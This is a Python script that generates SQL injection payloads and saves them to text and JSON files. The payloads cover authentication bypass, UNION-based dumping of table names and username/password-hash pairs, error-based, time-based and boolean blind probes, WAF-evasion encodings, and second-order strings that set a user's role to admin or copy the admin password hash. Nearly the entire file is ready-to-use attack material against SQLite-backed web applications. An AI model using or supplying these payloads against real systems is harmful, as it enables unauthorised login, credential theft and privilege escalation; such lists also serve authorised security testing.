#!/usr/bin/env python3
"""
SQL Injection Payload Generator
Generate various SQL injection payloads for testing
"""

import json
import random
import string
from pathlib import Path

class PayloadGenerator:
    def __init__(self):
        self.payloads = {
            'basic_auth_bypass': self.generate_basic_auth_bypass(),
            'union_injection': self.generate_union_payloads(),
            'error_based': self.generate_error_based(),
            'time_based': self.generate_time_based(),
            'boolean_blind': self.generate_boolean_blind(),
            'waf_bypass': self.generate_waf_bypass(),
            'second_order': self.generate_second_order(),
        }
    
    def generate_basic_auth_bypass(self):
        """Generate basic authentication bypass payloads"""
        return [
            "admin'--",
            "' OR '1'='1",
            "' OR '1'='1'--",
            "' OR '1'='1' #",
            "' OR 'a'='a",
            "' OR 1=1--",
            "') OR ('1'='1",
            "' OR '1'='1' /*",
            "' OR 'x'='x",
            "' OR 'abc'='abc'",
            "' OR 2>1 --",
            "' OR '1'='1' AND '1'='1",
            "' OR '1'='1' AND 1=1",
            "admin' or '1'='1",
            "admin' or 1=1--",
            "' or 1=1--",
            "' or 1=1#",
            "' or 1=1/*",
        ]
    
    def generate_union_payloads(self):
        """Generate UNION-based injection payloads"""
        payloads = []
        
        # Column count detection
        for i in range(1, 15):
            payloads.append(f"' ORDER BY {i}--")
        
        # UNION payloads with varying NULL counts
        for i in range(1, 10):
            nulls = ', '.join(['NULL'] * i)
            payloads.append(f"' UNION SELECT {nulls}--")
        
        # Specific UNION payloads for SQLite
        payloads.extend([
            "' UNION SELECT sqlite_version(),NULL--",
            "' UNION SELECT NULL,sqlite_version()--",
            "' UNION SELECT name,NULL FROM sqlite_master WHERE type='table'--",
            "' UNION SELECT tbl_name,NULL FROM sqlite_master WHERE type='table'--",
            "' UNION SELECT name,sql FROM sqlite_master WHERE type='table'--",
            "' UNION SELECT group_concat(tbl_name),NULL FROM sqlite_master WHERE type='table'--",
            "' UNION SELECT username,password_hash FROM users--",
            "' UNION SELECT username||':'||password_hash,NULL FROM users--",
        ])
        
        return payloads
    
    def generate_error_based(self):
        """Generate error-based injection payloads"""
        return [
            "' AND 1=CAST((SELECT sqlite_version()) AS INTEGER)--",
            "' OR 1=CAST((SELECT sqlite_version()) AS INTEGER)--",
            "' AND EXTRACTVALUE(1, CONCAT(0x3a, (SELECT sqlite_version())))--",
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(sqlite_version(),FLOOR(RAND(0)*2))x FROM sqlite_master GROUP BY x)a)--",
        ]
    
    def generate_time_based(self):
        """Generate time-based blind injection payloads"""
        return [
            "' AND (SELECT randomblob(1000000000))--",
            "' OR (SELECT randomblob(1000000000))--",
            "' AND (SELECT CASE WHEN (1=1) THEN randomblob(100000000) ELSE 0 END)--",
            "' AND (SELECT CASE WHEN (SUBSTR(sqlite_version(),1,1)='3') THEN randomblob(100000000) ELSE 0 END)--",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
        ]
    
    def generate_boolean_blind(self):
        """Generate boolean-based blind injection payloads"""
        return [
            "' AND 1=1--",
            "' AND 1=2--",
            "' OR 1=1--",
            "' OR 1=2--",
            "' AND (SELECT SUBSTR(sqlite_version(),1,1))='3'--",
            "' AND (SELECT ASCII(SUBSTR(sqlite_version(),1,1)))=51--",
            "' AND (SELECT COUNT(*) FROM sqlite_master WHERE type='table' AND name='users')>0--",
            "' AND (SELECT COUNT(*) FROM pragma_table_info('users') WHERE name='username')>0--",
        ]
    
    def generate_waf_bypass(self):
        """Generate WAF bypass payloads"""
        payloads = []
        
        # Case variation
        payloads.extend([
            "' oR '1'='1",
            "' Or '1'='1",
            "' OR '1'='1",
        ])
        
        # Whitespace obfuscation
        whitespace_variants = ['%0A', '%09', '%0D', '%0C', '%0B', '/**/']
        for ws in whitespace_variants:
            payloads.append(f"'{ws}OR{ws}'1'='1")
        
        # URL encoding
        payloads.extend([
            "%27%20OR%20%271%27%3D%271",
            "%27+OR+%271%27%3D%271",
            "%27%09OR%09%271%27%3D%271",
        ])
        
        # Double URL encoding
        payloads.append("%2527%2520OR%2520%25271%2527%253D%25271")
        
        # Unicode encoding
        payloads.extend([
            "'%u0020OR%u0020'1'='1",
            "%u0027%u0020OR%u0020%u00271%u0027%u003D%u00271",
        ])
        
        # Hex encoding
        payloads.append("0x27204f52202731273d2731")
        
        # Inline comment bypass
        payloads.extend([
            "'/*!50000OR*/'1'='1",
            "'/*!OR*/'1'='1",
        ])
        
        return payloads
    
    def generate_second_order(self):
        """Generate second-order injection payloads"""
        return [
            "admin'--",
            "test' OR '1'='1",
            "', role='admin' WHERE username='admin'--",
            "', password_hash=(SELECT password_hash FROM users WHERE username='admin') WHERE username='test'--",
            "%' UNION SELECT * FROM users--",
        ]
    
    def save_payloads(self, output_dir='payloads'):
        """Save payloads to files"""
        Path(output_dir).mkdir(exist_ok=True)
        
        # Save each category to separate file
        for category, payloads in self.payloads.items():
            filename = f"{output_dir}/{category}.txt"
            with open(filename, 'w', encoding='utf-8') as f:
                for payload in payloads:
                    f.write(f"{payload}\n")
            print(f"Saved {len(payloads)} payloads to {filename}")
        
        # Save all payloads to JSON
        json_file = f"{output_dir}/all_payloads.json"
        with open(json_file, 'w', encoding='utf-8') as f:
            json.dump(self.payloads, f, indent=2)
        print(f"Saved all payloads to {json_file}")
    
    def get_random_payload(self, category=None):
        """Get a random payload from specified category or all"""
        if category and category in self.payloads:
            return random.choice(self.payloads[category])
        else:
            # Get random category
            random_category = random.choice(list(self.payloads.keys()))
            return random.choice(self.payloads[random_category])
    
    def generate_custom_payload(self, base_payload, variations=5):
        """Generate variations of a base payload"""
        variations_list = []
        
        for i in range(variations):
            # Add random comments
            if random.choice([True, False]):
                comment = random.choice(['--', '#', '/* */'])
                variations_list.append(f"{base_payload}{comment}")
            
            # Add random whitespace
            if random.choice([True, False]):
                ws = random.choice([' ', '\t', '\n', '/**/'])
                parts = base_payload.split("'")
                if len(parts) > 1:
                    variations_list.append(f"{parts[0]}'{ws}{parts[1]}'")
        
        return variations_list

def main():
    print("[*] SQL Injection Payload Generator")
    print("[*] Generating payloads for testing...")
    
    generator = PayloadGenerator()
    
    # Display payload counts
    print("\nPayload categories:")
    for category, payloads in generator.payloads.items():
        print(f"  {category}: {len(payloads)} payloads")
    
    # Save payloads
    generator.save_payloads()
    
    print("\n[*] Payload generation complete!")

if __name__ == "__main__":
    main()